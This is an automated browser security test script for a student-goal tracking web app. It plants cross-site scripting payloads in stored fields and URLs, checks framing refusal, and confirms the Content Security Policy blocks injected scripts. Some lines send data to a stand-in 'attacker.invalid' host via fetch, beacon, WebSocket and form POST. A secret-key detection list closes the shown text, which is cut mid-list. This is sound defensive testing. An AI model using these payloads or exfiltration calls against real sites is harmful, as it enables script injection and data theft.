// Browser attack test for the built static app (run after `npm run build:static`; CI runs it on every pull request).
//
// It serves out/ from a small local web server that sends the same response headers as the live hosts
// (public/_headers, which a unit test keeps identical to netlify.toml), so the browser applies the real
// Content Security Policy, frame rules and the page's own <meta> policy. Then, in Chromium:
//
// 1. Hostile data: every text field the app stores (student and goal names, IEP fields, session notes and
//    activities, ABC incidents, task steps, goal templates, custom goal types, groups, ABC lists, the
//    organization and preparer names, ids) holds script-injection payloads, seeded into localStorage the way
//    the app stores it with passcode protection turned off. Every page is visited (report tabs, session details
//    and edit windows too) and must render the payloads as text: no payload may run, no element may carry an
//    on* attribute or a javascript: link, and the page may not ask for anything from another site.
//    This runs twice: with the real policy (which must report no violations at all), and with the policy
//    switched off, so a payload that only the policy stops is still found (the policy is the second line of
//    defence, not the only one).
// 2. Hostile addresses: ?studentId=, ?id=, ?group=, ?goalId= and #hash payloads.
// 3. Framing: the app loaded in a frame of another site (and of itself) must be refused.
// 4. The policy as the browser applies it: scripts, handlers, javascript: links, outside requests, form
//    targets and <base> added to the page at run time are all blocked.
// 5. The build itself: no source maps, no secret-looking files or keys, a service worker that stores only
//    this site's own GET responses and loads no other scripts.
//
// Exits non-zero with a list of every failure. SECURITY_E2E_SELF_TEST=1 plants an injection to show the checks catch it.

import { createServer } from 'node:http';
import { existsSync, readFileSync, readdirSync, statSync } from 'node:fs';
import { extname, join, normalize, relative, resolve, sep } from 'node:path';
import { chromium } from 'playwright';

const OUT = resolve('out');
const failures = [];
const warnings = [];
const fail = (msg) => failures.push(msg);

if (!existsSync(join(OUT, 'index.html'))) {
  console.error('security-e2e: out/ has no build. Run `npm run build:static` first.');
  process.exit(1);
}

// ---------------------------------------------------------------------------------------------------------
// The hosting headers, read like Cloudflare reads public/_headers: a path pattern line (* matches anything),
// then indented "Name: value" lines. Every matching rule applies.
function readHeaderRules() {
  const rules = [];
  let current = null;
  for (const line of readFileSync('public/_headers', 'utf8').split('\n')) {
    if (!line.trim() || line.trim().startsWith('#')) continue;
    if (!/^\s/.test(line)) {
      const pattern = new RegExp('^' + line.trim().split('*').map(s => s.replace(/[.+?^${}()|[\]\\]/g, '\\$&')).join('.*') + '$');
      current = { pattern, headers: [] };
      rules.push(current);
      continue;
    }
    const at = line.indexOf(':');
    if (current && at > 0) current.headers.push([line.slice(0, at).trim(), line.slice(at + 1).trim()]);
  }
  return rules;
}
const HEADER_RULES = readHeaderRules();
if (!HEADER_RULES.some(r => r.pattern.test('/dashboard/'))) fail('public/_headers: no rule applies to the app\'s pages');

const TYPES = {
  '.html': 'text/html; charset=utf-8', '.js': 'text/javascript; charset=utf-8', '.css': 'text/css; charset=utf-8',
  '.json': 'application/json', '.txt': 'text/plain; charset=utf-8', '.webmanifest': 'application/manifest+json',
  '.png': 'image/png', '.webp': 'image/webp', '.svg': 'image/svg+xml', '.ico': 'image/x-icon', '.woff2': 'font/woff2',
  '.mjs': 'text/javascript; charset=utf-8', '.wasm': 'application/wasm', '.map': 'application/json',
};

// A page without any security headers, used only to prove the framing check can tell a framed page from a
// refused one.
const CONTROL_PAGE = '/__frame-control__.html';

function serveApp(req, res) {
  const url = new URL(req.url, 'http://x');
  let pathname;
  try { pathname = decodeURIComponent(url.pathname); } catch { res.writeHead(400).end(); return; }
  if (pathname === CONTROL_PAGE) {
    res.writeHead(200, { 'Content-Type': 'text/html' }).end('<!doctype html><title>control</title><p id="control">framed</p>');
    return;
  }
  const headers = {};
  for (const rule of HEADER_RULES) if (rule.pattern.test(url.pathname)) for (const [k, v] of rule.headers) headers[k] = v;
  const file = normalize(join(OUT, pathname));
  if (file !== OUT && !file.startsWith(OUT + sep)) { res.writeHead(403, headers).end(); return; }
  // The host's own settings files are never served.
  if (['_headers', '_redirects'].includes(relative(OUT, file))) { res.writeHead(404, headers).end(); return; }
  let target = file;
  if (existsSync(target) && statSync(target).isDirectory()) {
    if (!pathname.endsWith('/')) { res.writeHead(308, { ...headers, Location: url.pathname + '/' + url.search }).end(); return; }
    target = join(target, 'index.html');
  }
  let status = 200;
  if (!existsSync(target) || !statSync(target).isFile()) { status = 404; target = join(OUT, '404.html'); }
  headers['Content-Type'] = TYPES[extname(target)] ?? 'application/octet-stream';
  res.writeHead(status, headers);
  if (req.method === 'HEAD') res.end(); else res.end(readFileSync(target));
}

// Another site (a different port is a different origin) that tries to show the app in a frame.
function serveAttacker(req, res) {
  const url = new URL(req.url, 'http://x');
  const src = url.searchParams.get('src') ?? '';
  res.writeHead(200, { 'Content-Type': 'text/html' })
    .end(`<!doctype html><title>attacker</title><iframe id="victim" src="${src.replace(/"/g, '&quot;')}" width="800" height="600"></iframe>`);
}

function listen(handler) {
  const server = createServer(handler);
  return new Promise((ok, ko) => {
    server.once('error', ko);
    server.listen(0, '127.0.0.1', () => ok(server));
  });
}

// ---------------------------------------------------------------------------------------------------------
// Hostile data. Each payload tries several ways to run __pwned(tag): a function this script exposes to the
// page, so a payload that runs is reported with the field it came from.
const MARK = 'XSSMARK';
const long = (tag) => `${MARK}-${tag} <img src=x onerror="__pwned('${tag}:img')"><svg onload="__pwned('${tag}:svg')"></svg>`
  + `<script>__pwned('${tag}:script')</script>"'></textarea></style></title><iframe srcdoc="<script>parent.__pwned('${tag}:srcdoc')</script>"></iframe>`
  + `<a href="javascript:__pwned('${tag}:href')">link</a><math><mtext><table><mglyph><style><img src=x onerror=__pwned('${tag}:mxss')>`
  + `{{constructor.constructor('__pwned("${tag}:tmpl")')()}} \${__pwned('${tag}:tpl')} <img src="https://attacker.invalid/${tag}.png">`;
// For fields capped at 30 to 60 characters.
const short = (tag, max = 60) => `${MARK}<img src=x onerror=__pwned('${tag}')>`.slice(0, max);
const jsUrl = (tag) => `javascript:__pwned('${tag}')`;

const UID = 'local-guest-user';
const HOSTILE_ID = `javascript:__pwned('id')//"><img src=x onerror=__pwned('id2')>`;
const STUDENT_ID = 'stu-hostile';
const day = (n) => { const d = new Date(); d.setDate(d.getDate() - n); return d; };
const isoDay = (n) => day(n).toISOString().slice(0, 10);

const customType = {
  id: `ct-${MARK}`, version: 1, name: short('ct-name'), description: long('ct-desc').slice(0, 240),
  // React sets colours through the style object (escaped), and the chart style tag reads them as CSS: a colour
  // that closes the rule or points at another site must not run anything or send a request.
  color: `red;}</style><script>__pwned('ct-color')</script><style>a{background:url(https://attacker.invalid/css)`,
  kind: 'counter', counter: { label: short('ct-counter', 40), perMinute: false },
  direction: 'increase', extras: { promptLevel: true, notes: true }, createdAt: '2026-09-01T00:00:00.000Z',
};
const goals = (prefix) => [
  { id: `${prefix}-g-artic`, name: long(`${prefix}-goal-name`), type: 'ARTICULATION', smartGoal: long(`${prefix}-smart`), sessionTargetValue: 80,
    baselineDate: isoDay(40), targetDate: isoDay(-40) },
  { id: `${prefix}-g-qual`, name: short(`${prefix}-qual`), type: 'QUALITATIVE_OBSERVATION', smartGoal: long(`${prefix}-qual-smart`) },
  { id: `${prefix}-g-abc`, name: short(`${prefix}-abc`), type: 'BEHAVIOR_ABC', smartGoal: long(`${prefix}-abc-smart`), sessionTargetValue: 2, targetDirection: 'decrease' },
  { id: `${prefix}-g-task`, name: short(`${prefix}-task`), type: 'TASK_ANALYSIS', smartGoal: long(`${prefix}-task-smart`), sessionTargetValue: 80,
    taskSteps: [short(`${prefix}-step1`, 120), long(`${prefix}-step2`).slice(0, 120)] },
  { id: `${prefix}-g-gas`, name: short(`${prefix}-gas`), type: 'GOAL_ATTAINMENT_SCALE', smartGoal: long(`${prefix}-gas-smart`),
    gasLevelDescriptions: [-2, -1, 0, 1, 2].map(l => short(`${prefix}-gas${l}`, 200)) },
  { id: `${prefix}-g-item`, name: short(`${prefix}-item`), type: 'ITEM_MASTERY', smartGoal: long(`${prefix}-item-smart`),
    listItems: [short(`${prefix}-item1`), jsUrl(`${prefix}-item2`)] },
  { id: `${prefix}-g-custom`, name: short(`${prefix}-custom`), type: 'CUSTOM', smartGoal: long(`${prefix}-custom-smart`), customType },
];
const student = (id, prefix) => ({
  id, name: short(`${prefix}-student`), userId: UID, createdAt: '2026-09-01T00:00:00.000Z', goals: goals(prefix),
  iep: { iepDate: isoDay(200), annualReviewDate: isoDay(-12), reevaluationDate: isoDay(5) },
});
const sessionFor = (stu, prefix, n) => ({
  sessionId: `${prefix}-s${n}-${MARK}`, studentId: stu.id, studentName: stu.name, userId: UID,
  date: day(n * 3 + 1).toISOString(), time: '09:00', endTime: '09:30',
  activity: long(`${prefix}-activity${n}`), notes: long(`${prefix}-notes${n}`), originalGoalHeaders: stu.goals,
  goals: [
    { goalId: `${prefix}-g-artic`, goalName: stu.goals[0].name, goalType: 'ARTICULATION', data: { correct: 6 + n, incorrect: 3, notes: long(`${prefix}-gnotes${n}`), promptLevel: short(`${prefix}-prompt`) } },
    { goalId: `${prefix}-g-qual`, goalName: stu.goals[1].name, goalType: 'QUALITATIVE_OBSERVATION', data: { observation: long(`${prefix}-obs${n}`), notes: long(`${prefix}-qnotes${n}`), recorded: true } },
    { goalId: `${prefix}-g-abc`, goalName: stu.goals[2].name, goalType: 'BEHAVIOR_ABC', data: { recorded: true, incidentCount: 1, incidents: [{
      time: day(n * 3 + 1).toISOString(), antecedent: short(`${prefix}-ante`), behavior: short(`${prefix}-beh`), consequence: short(`${prefix}-cons`),
      antecedents: [short(`${prefix}-ante`)], behaviors: [short(`${prefix}-beh`)], consequences: [short(`${prefix}-cons`)], fn: 'Escape', fns: ['Escape'],
    }] } },
    { goalId: `${prefix}-g-gas`, goalName: stu.goals[4].name, goalType: 'GOAL_ATTAINMENT_SCALE', data: { gasLevel: (n % 3) - 1, recorded: true } },
    { goalId: `${prefix}-g-custom`, goalName: stu.goals[6].name, goalType: 'CUSTOM', data: { count: n + 2, recorded: true, notes: long(`${prefix}-cnotes${n}`) } },
  ],
});
const students = [student(STUDENT_ID, 'a'), student(HOSTILE_ID, 'b')];
const sessions = students.flatMap((s, i) => [0, 1, 2, 3].map(n => sessionFor(s, i ? 'b' : 'a', n)));
const SEED = {
  tallymetrics_passcode_decision_v1: JSON.stringify({ v: 1, choice: 'opted-out', at: new Date().toISOString() }),
  [`tallymetrics_students_v2_${UID}`]: JSON.stringify(students),
  [`tallymetrics_sessions_v2_${UID}`]: JSON.stringify(sessions),
  [`tallymetrics_goal_templates_v2_${UID}`]: JSON.stringify([{
    id: `tpl-${MARK}`, name: long('tpl-name'), type: 'ARTICULATION', smartGoalPrompt: long('tpl-prompt'), generatedSmartGoal: long('tpl-goal'),
    createdAt: '2026-09-01T00:00:00.000Z', isDefault: false, userId: UID, category: short('tpl-cat'), source: short('tpl-src'), bankId: jsUrl('tpl-bank'),
  }, {
    id: `tpl-custom-${MARK}`, name: short('tpl-custom'), type: 'CUSTOM', smartGoalPrompt: long('tplc-prompt'), generatedSmartGoal: long('tplc-goal'),
    createdAt: '2026-09-01T00:00:00.000Z', isDefault: false, userId: UID, customType,
  }]),
  [`tallymetrics_custom_goal_types_v1_${UID}`]: JSON.stringify([customType]),
  [`tallymetrics_student_groups_v1_${UID}`]: JSON.stringify([{ id: `grp-${MARK}"><img src=x onerror=__pwned('grp-id')>`, name: long('group-name'), studentIds: [STUDENT_ID, HOSTILE_ID] }]),
  tallymetrics_abc_lists: JSON.stringify({
    antecedents: [short('abc-ante'), jsUrl('abc-ante-js')], behaviors: [short('abc-beh')], consequences: [{ label: short('abc-cons'), fn: 'Escape' }],
  }),
  tallymetrics_organization_name: long('org'),
  tallymetrics_report_preparer: long('preparer'),
  tallymetrics_report_student: JSON.stringify(STUDENT_ID),
  tallymetrics_open_student: JSON.stringify(STUDENT_ID),
};

// ---------------------------------------------------------------------------------------------------------
// Runs in every page and frame before the app: records payloads that run and policy violations.
function pageProbe() {
  window.addEventListener('securitypolicyviolation', (e) => {
    window.__cspViolation?.({ directive: e.violatedDirective, blocked: e.blockedURI || 'inline', source: e.sourceFile || location.href, line: e.lineNumber });
  }, true);
  // The app never opens these; a payload's favourite way to show it ran.
  for (const name of ['alert', 'confirm', 'prompt', 'print']) {
    window[name] = (...args) => { window.__pwned?.(`${name}(${String(args[0]).slice(0, 60)})`); return name === 'confirm' ? false : null; };
  }
}

// Looks through the rendered page for anything the hostile data turned into markup.
function inspectDom(mark) {
  const issues = [];
  const appOrigin = location.origin;
  const describe = (el) => `<${el.tagName.toLowerCase()}${el.id ? '#' + el.id : ''}>`;
  const roots = [document];
  for (let i = 0; i < roots.length; i++) {
    for (const el of roots[i].querySelectorAll('*')) {
      if (el.shadowRoot) roots.push(el.shadowRoot);
      for (const attr of el.attributes) {
        const name = attr.name.toLowerCase();
        const value = attr.value.replace(/[\u0000- \u007f- ]/g, '').toLowerCase();
        if (name.startsWith('on')) issues.push(`${describe(el)} has an event handler attribute ${name}="${attr.value.slice(0, 80)}"`);
        if (['href', 'src', 'action', 'formaction', 'xlink:href', 'data', 'poster', 'background', 'srcset', 'ping'].includes(name)) {
          if (/^(javascript|vbscript):/.test(value)) issues.push(`${describe(el)} has ${name}="${attr.value.slice(0, 80)}"`);
          if (value.startsWith('data:') && !(el.tagName === 'IMG' && /^data:image\/(png|jpe?g|gif|webp)/.test(value))) issues.push(`${describe(el)} has ${name}=data:${attr.value.slice(5, 60)}`);
          if (/^(https?:)?\/\//.test(value)) {
            try { if (new URL(attr.value, location.href).origin !== appOrigin) issues.push(`${describe(el)} points ${name} at another site: ${attr.value.slice(0, 80)}`); } catch { /* not a URL */ }
          }
        }
        if (name === 'srcdoc') issues.push(`${describe(el)} has srcdoc`);
        if (name === 'style' && /url\(\s*['"]?\s*(https?:)?\/\//i.test(attr.value)) issues.push(`${describe(el)} style loads ${attr.value.slice(0, 80)}`);
      }
      const tag = el.tagName;
      if (['IFRAME', 'FRAME', 'OBJECT', 'EMBED', 'BASE', 'PORTAL'].includes(tag)) issues.push(`unexpected ${describe(el)} in the page`);
      if (tag === 'META' && /refresh/i.test(el.getAttribute('http-equiv') ?? '')) issues.push('a <meta http-equiv=refresh> in the page');
      if (tag === 'SCRIPT' && (el.textContent ?? '').includes('__pwned')) issues.push('a <script> holding a payload is in the page');
      if (tag === 'STYLE' && /url\(\s*['"]?\s*(https?:)?\/\//i.test(el.textContent ?? '')) issues.push(`a <style> loads from another site: ${(el.textContent ?? '').slice(0, 120)}`);
      if (tag === 'STYLE' && (el.textContent ?? '').includes('__pwned')) issues.push(`a payload reached a <style> as CSS: ${(el.textContent ?? '').replace(/\s+/g, ' ').slice(0, 160)}`);
    }
  }
  return { issues, rendered: document.body?.innerText.includes(mark) ?? false };
}

// ---------------------------------------------------------------------------------------------------------
const appServer = await listen(serveApp);
const attackerServer = await listen(serveAttacker);
const APP = `http://127.0.0.1:${appServer.address().port}`;
// localhost and 127.0.0.1 are different sites to the browser.
const ATTACKER = `http://localhost:${attackerServer.address().port}`;

let browser;
try {
  browser = await chromium.launch();
} catch (error) {
  // The browser preinstalled on a development machine may be a different build from the pinned Playwright.
  const fallback = '/opt/pw-browsers/chromium';
  if (!existsSync(fallback)) throw error;
  browser = await chromium.launch({ executablePath: fallback });
}

const isLocal = (u) => {
  if (u.startsWith('data:') || u.startsWith('blob:') || u.startsWith('about:')) return true;
  try { return new URL(u).origin === APP; } catch { return false; }
};

// Zod (the form and import checks) tests once whether it may compile code, with `try { Function('') } catch`, and
// works without it when the policy says no. That blocked test is the only string-to-code attempt the app makes, so
// it is not a failure; any other eval/Function the policy blocks is. Matched on the exact code in the chunk.
const ZOD_EVAL_PROBE = 'try{return Function(""),!0}catch(';
function isKnownEvalProbe(v) {
  if (v.blocked !== 'eval' || !/^script-src/.test(v.directive)) return false;
  try {
    const path = new URL(v.source).pathname;
    if (!path.startsWith('/_next/static/')) return false;
    const file = normalize(join(OUT, decodeURIComponent(path)));
    if (!file.startsWith(OUT + sep) || !existsSync(file)) return false;
    return readFileSync(file, 'utf8').split(ZOD_EVAL_PROBE).length === 2;
  } catch {
    return false;
  }
}

/** A browser context with the hostile data seeded, recording everything the pages do. */
async function hostileContext(label, { bypassCSP }) {
  const context = await browser.newContext({ bypassCSP, viewport: { width: 1280, height: 900 }, serviceWorkers: 'allow' });
  const record = { label, ran: [], violations: [], external: [], consoleErrors: [], pageErrors: [], dialogs: [], evalProbes: 0, cspConsole: [] };
  await context.exposeBinding('__pwned', ({ frame }, tag) => { record.ran.push(`${tag} (on ${frame.url()})`); });
  await context.exposeBinding('__cspViolation', (_source, v) => {
    if (!isKnownEvalProbe(v)) record.violations.push(`${v.directive} blocked ${v.blocked} at ${v.source}:${v.line}`);
    else record.evalProbes++;
  });
  await context.addInitScript(pageProbe);
  await context.addInitScript((seed) => {
    if (location.protocol !== 'http:' || sessionStorage.getItem('__seeded')) return;
    sessionStorage.setItem('__seeded', '1');
    for (const [k, v] of Object.entries(seed)) localStorage.setItem(k, v);
  }, SEED);
  // Nothing may leave the machine: every request to another origin is recorded and refused.
  context.on('request', (r) => { if (!isLocal(r.url())) record.external.push(`${r.method()} ${r.url()}`); });
  await context.route((url) => !isLocal(url.href), (route) => route.abort('blockedbyclient'));
  context.on('page', (p) => attachPage(p, record));
  return { context, record };
}

function attachPage(page, record) {
  page.on('console', (msg) => {
    if (msg.type() !== 'error') return;
    const text = msg.text();
    // The policy's own console messages duplicate the violation events above, which are checked precisely.
    if (/content security policy|refused to (load|execute|frame|connect|apply)/i.test(text)) record.cspConsole.push(text.slice(0, 240));
    else record.consoleErrors.push(`${page.url()}: ${text.slice(0, 240)}`);
  });
  page.on('pageerror', (err) => record.pageErrors.push(`${page.url()}: ${String(err.message).slice(0, 240)}`));
  page.on('dialog', (d) => { record.dialogs.push(`${d.type()}: ${d.message().slice(0, 120)}`); d.dismiss().catch(() => {}); });
}

async function settle(page, ms = 600) {
  await page.waitForLoadState('load').catch(() => {});
  await page.waitForTimeout(ms);
}

async function inspect(page, record, where, { expectData = false } = {}) {
  let result;
  try {
    result = await page.evaluate(inspectDom, MARK);
  } catch (error) {
    fail(`[${record.label}] ${where}: the page could not be inspected (${error.message.split('\n')[0]})`);
    return;
  }
  for (const issue of result.issues) fail(`[${record.label}] ${where}: ${issue}`);
  if (expectData && !result.rendered) {
    // Wait a little longer for data loaded after the first paint before calling it a seeding failure.
    await page.waitForFunction((m) => document.body?.innerText.includes(m), MARK, { timeout: 8000 }).catch(() => {
      fail(`[${record.label}] ${where}: the hostile data was not shown, so the page was not really tested (seeding failed?)`);
    });
  }
}

async function visit(page, record, path, opts = {}) {
  try {
    await page.goto(APP + path, { waitUntil: 'load', timeout: 30000 });
  } catch (error) {
    fail(`[${record.label}] ${path}: did not load (${error.message.split('\n')[0]})`);
    return false;
  }
  await settle(page, opts.wait ?? 800);
  await inspect(page, record, path, opts);
  return true;
}

/** Clicks each element matching the selector in turn, inspecting what it opens, then closes it. */
async function openEach(page, record, where, selector, limit) {
  const count = Math.min(await page.locator(selector).count(), limit);
  if (count === 0) fail(`[${record.label}] ${where}: found nothing to open for ${selector}`);
  for (let i = 0; i < count; i++) {
    const target = page.locator(selector).nth(i);
    try {
      await target.scrollIntoViewIfNeeded({ timeout: 3000 });
      await target.click({ timeout: 5000 });
    } catch (error) {
      fail(`[${record.label}] ${where}: could not open ${selector} #${i + 1} (${error.message.split('\n')[0]})`);
      continue;
    }
    await page.waitForTimeout(700);
    await inspect(page, record, `${where} → ${selector} #${i + 1}`, { expectData: true });
    // Close it (a second Escape answers a "discard changes?" question).
    for (let k = 0; k < 3 && await page.locator('[role="dialog"], [role="alertdialog"]').count(); k++) {
      await page.keyboard.press('Escape');
      await page.waitForTimeout(300);
    }
  }
}

async function clickAllTabs(page, record, where) {
  const seen = new Set();
  for (let round = 0; round < 40; round++) {
    const tabs = page.locator('[role="tab"]');
    const n = await tabs.count();
    let clicked = false;
    for (let i = 0; i < n; i++) {
      const tab = tabs.nth(i);
      const key = `${i}:${(await tab.innerText().catch(() => '')).trim()}`;
      if (seen.has(key)) continue;
      seen.add(key);
      if (!(await tab.isVisible().catch(() => false))) continue;
      await tab.click({ timeout: 5000 }).catch(() => {});
      await page.waitForTimeout(700);
      await inspect(page, record, `${where} → tab "${key.split(':').slice(1).join(':')}"`);
      clicked = true;
      break;
    }
    if (!clicked) break;
  }
  if (seen.size === 0) fail(`[${record.label}] ${where}: no tabs found to open`);
  return seen.size;
}

const q = encodeURIComponent;
const URL_PAYLOAD = `"><img src=x onerror=__pwned('url')>`;

async function crawl(label, bypassCSP) {
  const { context, record } = await hostileContext(label, { bypassCSP });
  const page = await context.newPage();

  await visit(page, record, '/', { wait: 1500 });
  if (process.env.SECURITY_E2E_SELF_TEST) {
    // Proves the checks catch an injection: SECURITY_E2E_SELF_TEST=1 must make this script fail, in both passes.
    await page.evaluate(() => document.body.insertAdjacentHTML('beforeend',
      `<img src="x" onerror="__pwned('self-test')"><a href="javascript:void 0">x</a><img src="https://attacker.invalid/self-test.png">`));
    await page.waitForTimeout(500);
    await inspect(page, record, 'self-test');
  }
  if (await visit(page, record, '/dashboard/', { expectData: true })) {
    // Both students, including the one whose id is itself a payload, must have been loaded.
    for (const tag of ['a-student', 'b-student']) {
      const shown = await page.waitForFunction((t) => document.body.innerText.includes(`__pwned('${t}')`), tag, { timeout: 8000 }).then(() => true, () => false);
      if (!shown) fail(`[${label}] /dashboard/: the seeded student ${tag} was not shown, so its data was not tested`);
    }
  }
  await visit(page, record, '/student-profile/', { expectData: true });
  if (await visit(page, record, `/student-profile/view/?id=${q(STUDENT_ID)}`, { expectData: true, wait: 1200 })) {
    await openEach(page, record, 'student profile', 'button:has-text("Edit")', 2);
  }
  await visit(page, record, `/student-profile/view/?id=${q(HOSTILE_ID)}`, { expectData: true, wait: 1200 });
  await visit(page, record, `/data-entry/?studentId=${q(STUDENT_ID)}`, { expectData: true, wait: 1500 });
  await visit(page, record, `/data-entry/?group=${q(JSON.parse(SEED[`tallymetrics_student_groups_v1_${UID}`])[0].id)}`, { expectData: true, wait: 1500 });
  if (await visit(page, record, `/analysis-report/?studentId=${q(STUDENT_ID)}`, { expectData: true, wait: 1500 })) {
    record.tabs = await clickAllTabs(page, record, 'analysis-report');
  }
  await visit(page, record, `/analysis-report/?studentId=${q(HOSTILE_ID)}`, { expectData: true, wait: 1500 });
  await visit(page, record, `/progress-report/?studentId=${q(STUDENT_ID)}`, { expectData: true, wait: 1500 });
  if (await visit(page, record, '/manage-sessions/', { expectData: true, wait: 1200 })) {
    await openEach(page, record, 'manage-sessions', 'button[aria-label="View Details"]', 3);
    await openEach(page, record, 'manage-sessions', 'button[aria-label="Edit Session"]', 3);
  }
  await visit(page, record, '/goal-templates/', { expectData: true });
  await visit(page, record, '/settings/', { expectData: true, wait: 1200 });
  for (const path of ['/help/', '/changelog/', '/privacy/', '/login/', '/no-such-page/']) await visit(page, record, path);

  // Hostile addresses: the app reads ?studentId=, ?id=, ?group= and ?goalId=, and help pages use #anchors.
  for (const path of [
    `/analysis-report/?studentId=${q(URL_PAYLOAD)}#${q(URL_PAYLOAD)}`,
    `/analysis-report/?studentId=${q(jsUrl('qs-js'))}`,
    `/progress-report/?studentId=${q(URL_PAYLOAD)}`,
    `/student-profile/view/?id=${q(URL_PAYLOAD)}`,
    `/data-entry/?studentId=${q(URL_PAYLOAD)}&group=${q(URL_PAYLOAD)}&goalId=${q(URL_PAYLOAD)}`,
    `/data-entry/?studentId=${q(STUDENT_ID)}&goalId=${q(jsUrl('goal-js'))}`,
    `/help/#${URL_PAYLOAD}`,
    `/dashboard/#javascript:__pwned('hash')`,
    `/dashboard/?__proto__[x]=1&constructor[prototype][y]=1`,
  ]) await visit(page, record, path, { wait: 1000 });
  const polluted = await page.evaluate(() => ({}).x !== undefined || ({}).y !== undefined).catch(() => false);
  if (polluted) fail(`[${label}] the address polluted Object.prototype`);

  await context.close();
  return record;
}

/** Loads the app inside a frame on another site (and on itself): the hosting headers must refuse it. */
async function framing() {
  const context = await browser.newContext();
  const page = await context.newPage();
  const framed = async (src) => {
    await page.goto(`${ATTACKER}/?src=${q(src)}`, { waitUntil: 'load' });
    await page.waitForTimeout(1500);
    const frame = page.frames().find(f => f !== page.mainFrame());
    if (!frame) return { loaded: false, url: '(no frame)' };
    const origin = await frame.evaluate(() => location.origin).catch(() => 'null');
    const hasApp = await frame.evaluate(() => !!document.querySelector('#__next, body > div, #control')).catch(() => false);
    return { loaded: origin === APP && hasApp, url: frame.url() };
  };
  const control = await framed(APP + CONTROL_PAGE);
  if (!control.loaded) fail(`framing: the control page without headers did not load in a frame (${control.url}), so the framing check can't tell a refused frame apart`);
  for (const path of ['/', '/dashboard/', '/settings/', '/sw.js']) {
    const r = await framed(APP + path);
    if (r.loaded) fail(`framing: ${path} loaded inside a frame on another site (clickjacking)`);
  }
  // A page of the app framing another page of the app (frame-ancestors 'none' refuses this too).
  await page.goto(APP + '/help/', { waitUntil: 'load' });
  await page.evaluate((src) => { const f = document.createElement('iframe'); f.src = src; document.body.append(f); }, APP + '/dashboard/');
  await page.waitForTimeout(1500);
  const inner = page.frames().find(f => f !== page.mainFrame());
  const innerOrigin = inner ? await inner.evaluate(() => location.origin).catch(() => 'null') : 'null';
  if (innerOrigin === APP) fail('framing: /dashboard/ loaded inside a frame on the app itself');
  await context.close();
}

/**
 * The policy as the browser applies it to a real page: everything below is added to the page at run time, as
 * an injection would be, and must be blocked.
 */
async function policyProbes() {
  const context = await browser.newContext();
  const ran = [];
  const external = [];
  const blockedByPolicy = [];
  await context.exposeBinding('__pwned', (_s, tag) => { ran.push(tag); });
  // A request the policy blocks still shows in the browser's network log (failed with ERR_BLOCKED_BY_CSP); only
  // one that reaches this handler was really about to be sent.
  await context.route((url) => !isLocal(url.href), (route) => { external.push(route.request().url()); return route.abort('blockedbyclient'); });
  context.on('requestfailed', (r) => { if (!isLocal(r.url()) && /^csp$|BLOCKED_BY_CSP/i.test(r.failure()?.errorText ?? '')) blockedByPolicy.push(r.url()); });
  const page = await context.newPage();
  const res = await page.goto(APP + '/dashboard/', { waitUntil: 'load' });
  const headers = res?.headers() ?? {};
  for (const [name, part] of [['content-security-policy', "frame-ancestors 'none'"], ['x-frame-options', 'DENY'], ['x-content-type-options', 'nosniff']]) {
    if (!(headers[name] ?? '').includes(part)) fail(`headers: /dashboard/ was not served with ${name}: ${part} (the test server did not apply public/_headers)`);
  }
  await page.waitForTimeout(800);
  const violations = await page.evaluate(async () => {
    const seen = [];
    document.addEventListener('securitypolicyviolation', (e) => seen.push(e.violatedDirective.split(' ')[0]));
    const add = (html) => { const d = document.createElement('div'); d.innerHTML = html; document.body.append(d); return d; };
    const s = document.createElement('script'); s.textContent = "__pwned('dom-inline-script')"; document.body.append(s);
    const ext = document.createElement('script'); ext.src = 'https://attacker.invalid/x.js'; document.body.append(ext);
    const dataScript = document.createElement('script'); dataScript.src = "data:text/javascript,__pwned('data-script')"; document.body.append(dataScript);
    add(`<img src="x" onerror="__pwned('dom-handler')">`);
    const a = add(`<a href="javascript:__pwned('dom-js-url')">x</a>`).querySelector('a'); a.click();
    add(`<iframe srcdoc="<script>parent.__pwned('dom-srcdoc')</script>"></iframe>`);
    add(`<object data="data:text/html,<script>parent.__pwned('object')</script>"></object>`);
    const img = new Image(); img.src = 'https://attacker.invalid/beacon.png';
    try { await fetch('https://attacker.invalid/exfil', { method: 'POST', body: 'x', mode: 'no-cors' }); } catch { /* blocked */ }
    try { navigator.sendBeacon('https://attacker.invalid/beacon', 'x'); } catch { /* blocked */ }
    try { new WebSocket('wss://attacker.invalid/ws'); } catch { /* blocked */ }
    const base = document.createElement('base'); base.href = 'https://attacker.invalid/'; document.head.append(base);
    const baseApplied = new URL(document.baseURI).origin === 'https://attacker.invalid';
    base.remove();
    const form = add(`<form action="https://attacker.invalid/steal" method="post" target="_self"><input name="x" value="y"></form>`).querySelector('form');
    try { form.requestSubmit(); } catch { /* blocked */ }
    // A handler set as an attribute by script (as a DOM-based injection would) can't run either.
    const handler = document.createElement('div');
    handler.setAttribute('onclick', "__pwned('attr-set')"); document.body.append(handler); handler.click();
    await new Promise(r => setTimeout(r, 1500));
    return { seen: [...new Set(seen)], baseApplied };
  });
  // eval/Function can't be tried from here: the test's own code is exempt from the policy. The crawl checks that the
  // app's code makes no such attempt beyond Zod's blocked probe (isKnownEvalProbe).
  if (violations.baseApplied) fail('policy: a <base> pointing at another site changed the page\'s base address (base-uri)');
  for (const directive of ['script-src-elem', 'script-src-attr', 'img-src', 'connect-src', 'form-action', 'base-uri']) {
    if (!violations.seen.some(v => v.startsWith(directive) || (directive.startsWith('script-src') && v === 'script-src'))) {
      fail(`policy: injecting content for ${directive} raised no policy violation (seen: ${violations.seen.join(', ') || 'none'})`);
    }
  }
  await page.waitForTimeout(500);
  for (const tag of ran) fail(`policy: a script added at run time ran (${tag})`);
  for (const url of external) fail(`policy: a request to another site was sent (not blocked by the policy): ${url}`);
  await context.close();
  return blockedByPolicy.length;
}

// ---------------------------------------------------------------------------------------------------------
// The build itself.
function* walk(dir) {
  for (const name of readdirSync(dir)) {
    const p = join(dir, name);
    if (statSync(p).isDirectory()) yield* walk(p); else yield p;
  }
}
function buildChecks() {
  const SECRET_NAME = /(^|\/)(\.env.*|.*\.pem|.*\.key|.*\.keystore|.*\.jks|.*\.p12|id_rsa.*|\.npmrc|\.git(\/|$).*|.*\.map|\.DS_Store|tsconfig\.tsbuildinfo|package(-lock)?\.json|wrangler.*\.jsonc?|netlify\.toml)$/i;
  const SECRET_TEXT = [
    [/-----BEGIN [A-Z ]*PRIVATE KEY-----/, 'a private key'],
    [/\bAKIA[0-9A-Z]{16}\b/, 'an AWS access key'],
    [/\bgh[pousr]_[A-Za-z0-9]{36,}\b/, 'a GitHub token'],
    [/\bsk-(ant-|proj-)?[A-Za-z0-9_-]{32,}/, 'an API secret key'],
